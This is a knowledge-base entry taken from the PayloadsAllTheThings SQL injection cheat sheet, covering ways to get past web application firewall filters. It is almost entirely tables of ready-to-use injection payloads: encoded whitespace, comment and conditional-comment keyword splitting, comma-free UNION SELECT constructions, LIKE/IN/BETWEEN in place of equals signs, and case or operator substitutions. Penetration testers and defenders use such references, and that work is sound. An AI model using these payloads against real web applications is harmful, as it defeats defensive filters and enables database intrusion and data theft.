---
id: patt-sql-injection-generic-waf-bypass
name: SQL Injection — Generic WAF Bypass
description: ---
tags: [web, payloadsallthethings, sqli, sql-injection]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:SQL Injection/README.md
---

## Generic WAF Bypass

---

### No Space Allowed

Some web applications attempt to secure their SQL queries by blocking or stripping space characters to prevent simple SQL injection attacks. However, attackers can bypass these filters by using alternative whitespace characters, comments, or creative use of parentheses.

#### Alternative Whitespace Characters

Most databases interpret certain ASCII control characters and encoded spaces (such as tabs, newlines, etc.) as whitespace in SQL statements. By encoding these characters, attackers can often evade space-based filters.

| Example Payload          | Description                     |
| ------------------------ | ------------------------------- |
| `?id=1%09and%091=1%09--` | `%09` is tab (`\t`)             |
| `?id=1%0Aand%0A1=1%0A--` | `%0A` is line feed (`\n`)       |
| `?id=1%0Band%0B1=1%0B--` | `%0B` is vertical tab           |
| `?id=1%0Cand%0C1=1%0C--` | `%0C` is form feed              |
| `?id=1%0Dand%0D1=1%0D--` | `%0D` is carriage return (`\r`) |
| `?id=1%A0and%A01=1%A0--` | `%A0` is non-breaking space     |

**ASCII Whitespace Support by Database**:

| DBMS       | Supported Whitespace Characters (Hex)             |
| ---------- | ------------------------------------------------- |
| SQLite3    | 0A, 0D, 0C, 09, 20                                |
| MySQL 5    | 09, 0A, 0B, 0C, 0D, A0, 20                        |
| MySQL 3    | 01–1F, 20, 7F, 80, 81, 88, 8D, 8F, 90, 98, 9D, A0 |
| PostgreSQL | 0A, 0D, 0C, 09, 20                                |
| Oracle 11g | 00, 0A, 0D, 0C, 09, 20                            |
| MSSQL      | 01–1F, 20                                         |

#### Bypassing with Comments and Parentheses

SQL allows comments and grouping, which can break up keywords and queries, thus defeating space filters:

| Bypass                                    | Technique           |
| ----------------------------------------- | ------------------- |
| `?id=1/*comment*/AND/**/1=1/**/--`        | Comment             |
| `?id=1/*!12345UNION*//*!12345SELECT*/1--` | Conditional comment |
| `?id=(1)and(1)=(1)--`                     | Parenthesis         |

### No Comma Allowed

Bypass using `OFFSET`, `FROM` and `JOIN`.

| Forbidden           | Bypass                                                                               |
| ------------------- | ------------------------------------------------------------------------------------ |
| `LIMIT 0,1`         | `LIMIT 1 OFFSET 0`                                                                   |
| `SUBSTR('SQL',1,1)` | `SUBSTR('SQL' FROM 1 FOR 1)`                                                         |
| `SELECT 1,2,3,4`    | `UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c JOIN (SELECT 4)d` |

### No Equal Allowed

Bypass using LIKE/NOT IN/IN/BETWEEN

| Bypass    | SQL Example                                |
| --------- | ------------------------------------------ |
| `LIKE`    | `SUBSTRING(VERSION(),1,1)LIKE(5)`          |
| `NOT IN`  | `SUBSTRING(VERSION(),1,1)NOT IN(4,3)`      |
| `IN`      | `SUBSTRING(VERSION(),1,1)IN(4,3)`          |
| `BETWEEN` | `SUBSTRING(VERSION(),1,1) BETWEEN 3 AND 4` |

### Case Modification

Bypass using uppercase/lowercase.

| Bypass | Technique  |
| ------ | ---------- |
| `AND`  | Uppercase  |
| `and`  | Lowercase  |
| `aNd`  | Mixed case |

Bypass using keywords case insensitive or an equivalent operator.

| Forbidden | Bypass                      |
| --------- | --------------------------- |
| `AND`     | `&&`                        |
| `OR`      | `\|\|`                      |
| `=`       | `LIKE`, `REGEXP`, `BETWEEN` |
| `>`       | `NOT BETWEEN 0 AND X`       |
| `WHERE`   | `HAVING`                    |
